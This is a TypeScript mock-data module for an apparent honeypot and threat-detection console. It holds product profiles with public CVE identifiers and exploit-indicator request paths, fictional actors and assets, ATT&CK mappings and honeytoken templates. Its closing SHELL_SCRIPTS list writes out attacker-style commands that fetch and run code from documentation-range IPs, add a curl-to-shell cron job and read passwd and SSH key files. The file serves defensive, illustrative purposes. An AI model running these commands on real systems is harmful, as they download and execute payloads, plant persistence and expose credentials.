/**
 * UNVERIFIED — not captured from a reference system.
 *
 * Illustrative reference data for the console's mock API: product profiles, vulnerability labels,
 * fictional organisations, actors and assets. Addresses come from the documentation ranges
 * (RFC 5737: 192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24; RFC 3849: 2001:db8::/32), AS numbers
 * from the documentation range (RFC 5398: 64496–64511), domains from `.example` (RFC 2606).
 * CVE identifiers are public; the request paths attached to them are labels for display and are
 * not exploit reproductions. Nothing here may be used to build a decoy response (rule R1).
 */

import type { HoneytokenKind } from '@/api/schemas';
import type { ExploitStage, SourceClass } from '@/domain/vocab';

export interface VulnDef {
  id: string;
  title: string;
  /** Representative request lines for display (method, path). */
  requests: readonly (readonly [string, string])[];
  techniques: readonly string[];
  /** Days before "now" when the mock first sees it. */
  firstSeenDaysAgo: number;
  /** Whether the organisation runs affected assets (exposure correlation, docs/05 §2.5). */
  exposed: boolean;
}

export interface ProductDef {
  key: string;
  product: string;
  vendor: string;
  profile: string;
  kind: 'edge' | 'web' | 'mail' | 'server' | 'fileserver';
  protocols: readonly ('http' | 'ssh' | 'smb')[];
  ports: Record<string, number>;
  /** Whether a live twin can run it (docs/08 D4); else dressed twin for post-exploitation. */
  twinCapable: boolean;
  loginRequest: readonly [string, string] | null;
  vulns: readonly VulnDef[];
  /** Whether the organisation runs this product (docs/05 §6 severity rules). */
  weRun: boolean;
}

export const PRODUCTS: readonly ProductDef[] = [
  {
    key: 'fortigate',
    product: 'FortiGate SSL VPN',
    vendor: 'Fortinet',
    profile: 'fortinet-fortigate@7.2.4',
    kind: 'edge',
    protocols: ['http', 'ssh'],
    ports: { http: 443, ssh: 22 },
    twinCapable: false,
    loginRequest: ['POST', '/remote/logincheck'],
    weRun: true,
    vulns: [
      {
        id: 'CVE-2024-21762',
        title: 'FortiOS SSL VPN out-of-bounds write',
        requests: [['POST', '/remote/hostcheck_validate']],
        techniques: ['T1190'],
        firstSeenDaysAgo: 80,
        exposed: true,
      },
      {
        id: 'CVE-2022-42475',
        title: 'FortiOS SSL VPN heap overflow',
        requests: [['POST', '/remote/error']],
        techniques: ['T1190'],
        firstSeenDaysAgo: 88,
        exposed: true,
      },
      {
        id: 'CVE-2018-13379',
        title: 'FortiOS SSL VPN path traversal',
        requests: [
          ['GET', '/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession'],
        ],
        techniques: ['T1190', 'T1552'],
        firstSeenDaysAgo: 89,
        exposed: false,
      },
    ],
  },
  {
    key: 'panos',
    product: 'PAN-OS GlobalProtect',
    vendor: 'Palo Alto Networks',
    profile: 'paloalto-panos@10.2.8',
    kind: 'edge',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: false,
    loginRequest: ['POST', '/global-protect/login.esp'],
    weRun: false,
    vulns: [
      {
        id: 'CVE-2024-3400',
        title: 'PAN-OS GlobalProtect command injection',
        requests: [['POST', '/ssl-vpn/hipreport.esp']],
        techniques: ['T1190', 'T1059.004'],
        firstSeenDaysAgo: 60,
        exposed: false,
      },
    ],
  },
  {
    key: 'ivanti',
    product: 'Ivanti Connect Secure',
    vendor: 'Ivanti',
    profile: 'ivanti-ics@22.4R2',
    kind: 'edge',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: false,
    loginRequest: ['POST', '/dana-na/auth/url_default/login.cgi'],
    weRun: false,
    vulns: [
      {
        id: 'CVE-2023-46805',
        title: 'Ivanti Connect Secure authentication bypass',
        requests: [['GET', '/api/v1/totp/user-backup-code/../../system/system-information']],
        techniques: ['T1190'],
        firstSeenDaysAgo: 70,
        exposed: false,
      },
      {
        id: 'CVE-2024-21887',
        title: 'Ivanti Connect Secure command injection',
        requests: [['GET', '/api/v1/totp/user-backup-code/../../license/keys-status/']],
        techniques: ['T1190', 'T1059'],
        firstSeenDaysAgo: 70,
        exposed: false,
      },
    ],
  },
  {
    key: 'netscaler',
    product: 'NetScaler ADC Gateway',
    vendor: 'Citrix',
    profile: 'citrix-netscaler@13.1-48.47',
    kind: 'edge',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: false,
    loginRequest: ['POST', '/cgi/login'],
    weRun: true,
    vulns: [
      {
        id: 'CVE-2023-4966',
        title: 'NetScaler session token disclosure',
        requests: [['GET', '/oauth/idp/.well-known/openid-configuration']],
        techniques: ['T1190', 'T1539'],
        firstSeenDaysAgo: 85,
        exposed: true,
      },
      {
        id: 'CVE-2023-3519',
        title: 'NetScaler unauthenticated code execution',
        requests: [['POST', '/gwtest/formssso?event=start&target=']],
        techniques: ['T1190', 'T1505.003'],
        firstSeenDaysAgo: 1,
        exposed: true,
      },
    ],
  },
  {
    key: 'asa',
    product: 'Cisco ASA WebVPN',
    vendor: 'Cisco',
    profile: 'cisco-asa@9.16.4',
    kind: 'edge',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: false,
    loginRequest: ['POST', '/+webvpn+/index.html'],
    weRun: false,
    vulns: [
      {
        id: 'CVE-2020-3452',
        title: 'Cisco ASA web services file read',
        requests: [
          ['GET', '/+CSCOT+/translation-table?type=mst&textdomain=/%2bCSCOE%2b/portal_inc.lua'],
        ],
        techniques: ['T1190'],
        firstSeenDaysAgo: 90,
        exposed: false,
      },
    ],
  },
  {
    key: 'exchange',
    product: 'Exchange Server',
    vendor: 'Microsoft',
    profile: 'microsoft-exchange@15.1.2507',
    kind: 'mail',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: true,
    loginRequest: ['POST', '/owa/auth.owa'],
    weRun: true,
    vulns: [
      {
        id: 'CVE-2021-34473',
        title: 'Exchange ProxyShell path confusion',
        requests: [
          [
            'GET',
            '/autodiscover/autodiscover.json?@example.com/mapi/nspi/?&Email=autodiscover/autodiscover.json%3F@example.com',
          ],
        ],
        techniques: ['T1190'],
        firstSeenDaysAgo: 90,
        exposed: false,
      },
      {
        id: 'CVE-2022-41082',
        title: 'Exchange ProxyNotShell remote PowerShell',
        requests: [['POST', '/autodiscover/autodiscover.json?@example.com/powershell/']],
        techniques: ['T1190', 'T1059.001'],
        firstSeenDaysAgo: 75,
        exposed: true,
      },
    ],
  },
  {
    key: 'wordpress',
    product: 'WordPress',
    vendor: 'WordPress',
    profile: 'wordpress@6.4.2',
    kind: 'web',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: true,
    loginRequest: ['POST', '/wp-login.php'],
    weRun: true,
    vulns: [
      {
        id: 'CVE-2024-27956',
        title: 'WP-Automatic plugin SQL injection',
        requests: [['POST', '/wp-content/plugins/wp-automatic/inc/csv.php']],
        techniques: ['T1190', 'T1505.003'],
        firstSeenDaysAgo: 40,
        exposed: false,
      },
    ],
  },
  {
    key: 'iis',
    product: 'IIS web server',
    vendor: 'Microsoft',
    profile: 'microsoft-iis@10.0',
    kind: 'web',
    protocols: ['http'],
    ports: { http: 443 },
    twinCapable: true,
    loginRequest: null,
    weRun: true,
    vulns: [],
  },
  {
    key: 'openssh',
    product: 'OpenSSH (Linux server)',
    vendor: 'OpenBSD',
    profile: 'openssh@8.9p1',
    kind: 'server',
    protocols: ['ssh'],
    ports: { ssh: 22 },
    twinCapable: true,
    loginRequest: null,
    weRun: true,
    vulns: [],
  },
  {
    key: 'smb',
    product: 'Windows file server',
    vendor: 'Microsoft',
    profile: 'windows-smb@2019',
    kind: 'fileserver',
    protocols: ['smb'],
    ports: { smb: 445 },
    twinCapable: true,
    loginRequest: null,
    weRun: true,
    vulns: [],
  },
];

export const PRODUCT_BY_KEY: ReadonlyMap<string, ProductDef> = new Map(
  PRODUCTS.map((p) => [p.key, p]),
);

export const ALL_VULNS: readonly (VulnDef & { product: string; productKey: string })[] =
  PRODUCTS.flatMap((p) => p.vulns.map((v) => ({ ...v, product: p.product, productKey: p.key })));

/** Fictional organisations used for personas. */
export const PERSONA_ORGS = [
  { name: 'Lakeside Freight', domain: 'lakeside-freight.example', branded: false },
  { name: 'Aurelia Retail Group', domain: 'aurelia-retail.example', branded: true },
  { name: 'Northgate Clinics', domain: 'northgate-clinics.example', branded: false },
  { name: 'Brightwater Utilities', domain: 'brightwater.example', branded: false },
] as const;

export const REGIONS = ['eu-west', 'eu-central', 'us-east', 'ap-southeast'] as const;

/** Kinds of the world's honeytokens, assigned in turn to its token trips (newest first). */
export const TOKEN_KINDS = [
  'credential',
  'api_key',
  'url',
  'dns_name',
  'document',
  'config_secret',
  'session_cookie',
] as const satisfies readonly HoneytokenKind[];

/** Fictional autonomous systems (documentation AS numbers). */
export const ASES = [
  { number: 64496, name: 'Example Hosting', country: 'NL', hosting: 'Hosting provider' },
  { number: 64497, name: 'Demo Cloud Compute', country: 'US', hosting: 'Cloud provider' },
  {
    number: 64498,
    name: 'Sample Residential Broadband',
    country: 'BR',
    hosting: 'Residential ISP',
  },
  { number: 64499, name: 'Placeholder Transit', country: 'DE', hosting: 'Transit' },
  { number: 64500, name: 'Example Hosting', country: 'NL', hosting: 'Hosting provider' },
  { number: 64501, name: 'Illustrative VPS', country: 'SG', hosting: 'VPS provider' },
  { number: 64502, name: 'Mock Mobile Carrier', country: 'VN', hosting: 'Mobile ISP' },
  { number: 64503, name: 'Specimen Datacenter', country: 'RU', hosting: 'Hosting provider' },
  {
    number: 64504,
    name: 'Test Bulletproof Hosting',
    country: 'MD',
    hosting: 'Bulletproof hosting',
  },
  { number: 64505, name: 'Research Scanning Project', country: 'US', hosting: 'Research network' },
  { number: 64506, name: 'Example Residential Proxy', country: 'US', hosting: 'Residential proxy' },
  { number: 64507, name: 'Demo Edge Network', country: 'FR', hosting: 'Hosting provider' },
] as const;

export const ACTOR_NAMES = [
  'Amber Heron',
  'Copper Lynx',
  'Glass Wren',
  'Iron Moth',
  'Quiet Otter',
  'Rust Falcon',
  'Silver Newt',
  'Teal Mantis',
  'Umber Crane',
  'Velvet Jackal',
  'Willow Gecko',
  'Zinc Badger',
  'Cobalt Finch',
  'Linen Viper',
  'Slate Ibis',
  'Ochre Marten',
  'Pewter Wasp',
  'Saffron Mole',
] as const;

export const ACTOR_CLASSES: readonly (readonly [SourceClass, number])[] = [
  ['exploit_sprayer', 7],
  ['commodity_bot', 5],
  ['hands_on_operator', 4],
  ['targeted', 2],
];

/** Tool labels used for attribution display; public tool names. */
export const TOOLS = {
  scanner: ['zgrab2', 'masscan', 'nuclei'],
  brute: ['hydra', 'custom Go brute-forcer', 'ncrack'],
  exploit: ['nuclei', 'custom Python exploit', 'Metasploit module'],
  research: ['declared research scanner'],
  own: ['EASM platform (declared)'],
} as const;

export const USER_AGENTS = [
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 zgrab/0.x',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15',
  'python-requests/2.31.0',
  'curl/8.5.0',
  'Go-http-client/1.1',
  'Nuclei - Open-source project (github.com/projectdiscovery/nuclei)',
] as const;

export const SSH_CLIENTS = [
  'SSH-2.0-Go',
  'SSH-2.0-libssh_0.9.6',
  'SSH-2.0-OpenSSH_8.2p1',
  'SSH-2.0-PUTTY',
  'SSH-2.0-paramiko_3.4.0',
] as const;

/** Generic user names from brute-force word lists. */
export const GENERIC_USERNAMES = [
  'admin',
  'root',
  'test',
  'guest',
  'user',
  'support',
  'oracle',
  'ubuntu',
  'administrator',
  'vpn',
  'backup',
  'ftpuser',
] as const;

/** Fictional directory entries used for directory matching (docs/05 §2.6). */
export const DIRECTORY = [
  { username: 'alex.sample', match: 'user' },
  { username: 'casey.demo', match: 'user' },
  { username: 'jordan.placeholder', match: 'user' },
  { username: 'morgan.example', match: 'privileged' },
  { username: 'svc-backup-demo', match: 'privileged' },
  { username: 'adm-taylor.sample', match: 'privileged' },
  { username: 'ceo.office-demo', match: 'executive' },
] as const;

/** Mock asset inventory for exposure correlation (fictional hosts). */
export const EXPOSURE_ASSETS: Record<string, { name: string; version: string; owner: string }[]> = {
  'CVE-2024-21762': Array.from({ length: 14 }, (_, i) => ({
    name: `fgt-store-${String(i + 1).padStart(3, '0')}.corp.example`,
    version: i % 3 === 0 ? '7.2.4' : '7.0.12',
    owner: 'Network team',
  })),
  'CVE-2022-42475': [
    { name: 'fgt-dc-01.corp.example', version: '7.0.7', owner: 'Network team' },
    { name: 'fgt-dc-02.corp.example', version: '7.0.7', owner: 'Network team' },
    { name: 'fgt-lab-01.corp.example', version: '6.4.9', owner: 'Lab team' },
  ],
  'CVE-2023-4966': [
    { name: 'adc-gw-01.corp.example', version: '13.1-48.47', owner: 'Remote access team' },
    { name: 'adc-gw-02.corp.example', version: '13.1-48.47', owner: 'Remote access team' },
    { name: 'adc-gw-03.corp.example', version: '13.0-91.12', owner: 'Remote access team' },
    { name: 'adc-gw-dr.corp.example', version: '13.0-91.12', owner: 'Remote access team' },
  ],
  'CVE-2023-3519': [
    { name: 'adc-gw-03.corp.example', version: '13.0-91.12', owner: 'Remote access team' },
    { name: 'adc-gw-dr.corp.example', version: '13.0-91.12', owner: 'Remote access team' },
  ],
  'CVE-2022-41082': [
    { name: 'mail-hybrid-01.corp.example', version: '15.1.2507.6', owner: 'Messaging team' },
  ],
};

/** ATT&CK Enterprise tactics in matrix order, with the techniques the mock uses. */
export const ATTACK_TACTICS: readonly {
  id: string;
  name: string;
  techniques: readonly (readonly [string, string])[];
}[] = [
  {
    id: 'TA0043',
    name: 'Reconnaissance',
    techniques: [
      ['T1595', 'Active Scanning'],
      ['T1595.002', 'Vulnerability Scanning'],
    ],
  },
  {
    id: 'TA0001',
    name: 'Initial Access',
    techniques: [
      ['T1190', 'Exploit Public-Facing Application'],
      ['T1133', 'External Remote Services'],
      ['T1078', 'Valid Accounts'],
    ],
  },
  {
    id: 'TA0002',
    name: 'Execution',
    techniques: [
      ['T1059', 'Command and Scripting Interpreter'],
      ['T1059.001', 'PowerShell'],
      ['T1059.004', 'Unix Shell'],
    ],
  },
  {
    id: 'TA0003',
    name: 'Persistence',
    techniques: [
      ['T1505.003', 'Web Shell'],
      ['T1136', 'Create Account'],
      ['T1053', 'Scheduled Task/Job'],
    ],
  },
  {
    id: 'TA0004',
    name: 'Privilege Escalation',
    techniques: [['T1068', 'Exploitation for Privilege Escalation']],
  },
  {
    id: 'TA0005',
    name: 'Defense Evasion',
    techniques: [
      ['T1070', 'Indicator Removal'],
      ['T1027', 'Obfuscated Files or Information'],
    ],
  },
  {
    id: 'TA0006',
    name: 'Credential Access',
    techniques: [
      ['T1110', 'Brute Force'],
      ['T1110.003', 'Password Spraying'],
      ['T1552', 'Unsecured Credentials'],
      ['T1539', 'Steal Web Session Cookie'],
    ],
  },
  {
    id: 'TA0007',
    name: 'Discovery',
    techniques: [
      ['T1082', 'System Information Discovery'],
      ['T1083', 'File and Directory Discovery'],
      ['T1135', 'Network Share Discovery'],
      ['T1046', 'Network Service Discovery'],
    ],
  },
  {
    id: 'TA0008',
    name: 'Lateral Movement',
    techniques: [['T1021.002', 'SMB/Windows Admin Shares']],
  },
  { id: 'TA0009', name: 'Collection', techniques: [['T1005', 'Data from Local System']] },
  {
    id: 'TA0011',
    name: 'Command and Control',
    techniques: [
      ['T1105', 'Ingress Tool Transfer'],
      ['T1071.001', 'Web Protocols'],
    ],
  },
  { id: 'TA0010', name: 'Exfiltration', techniques: [['T1041', 'Exfiltration Over C2 Channel']] },
  { id: 'TA0040', name: 'Impact', techniques: [['T1496', 'Resource Hijacking']] },
];

/** Honeytoken templates. */
export const HONEYTOKEN_TEMPLATES = [
  { kind: 'credential', label: 'VPN account svc-vpn-sync (honey)' },
  { kind: 'credential', label: 'wp-admin editor account (honey)' },
  { kind: 'api_key', label: 'Cloud storage API key in wp-config.php' },
  { kind: 'url', label: 'Backup portal URL in /etc/motd' },
  { kind: 'dns', label: 'backup-sync.corp.example lookup' },
  { kind: 'document', label: 'Payroll_2026.xlsx beacon' },
  { kind: 'config_secret', label: 'Database password in config.php.bak' },
  { kind: 'cookie', label: 'OWA session cookie (honey)' },
  { kind: 'credential', label: 'Domain account adm-backup-demo (honey)' },
  { kind: 'document', label: 'Network_diagram_store.pdf beacon' },
] as const;

export const PRODUCTION_SYSTEMS = [
  'Corporate VPN',
  'Webmail',
  'Cloud storage',
  'Domain controller',
  'Intranet portal',
] as const;

export const STAGE_WEIGHTS: readonly (readonly [ExploitStage, number])[] = [
  ['check', 50],
  ['trigger', 30],
  ['payload_delivery', 14],
  ['execution', 6],
];

/** Shell commands seen in illustrative interactive sessions. */
export const SHELL_SCRIPTS: readonly (readonly string[])[] = [
  [
    'uname -a',
    'id',
    'cat /proc/cpuinfo | grep name | wc -l',
    'free -m',
    'ls -la /tmp',
    'cd /tmp; wget http://192.0.2.10/bins/x86 -O .x; chmod +x .x; ./.x',
    'history -c',
  ],
  [
    'whoami',
    'cat /etc/passwd',
    'ps aux | head',
    'netstat -antp',
    'crontab -l',
    'echo "* * * * * curl -s http://192.0.2.44/u.sh | sh" | crontab -',
    'exit',
  ],
  [
    'w',
    'uname -m',
    'nproc',
    'cat /etc/os-release',
    'curl -s http://198.51.100.99/m.sh | sh',
    'ls ~/.ssh',
    'cat ~/.ssh/authorized_keys',
  ],
];
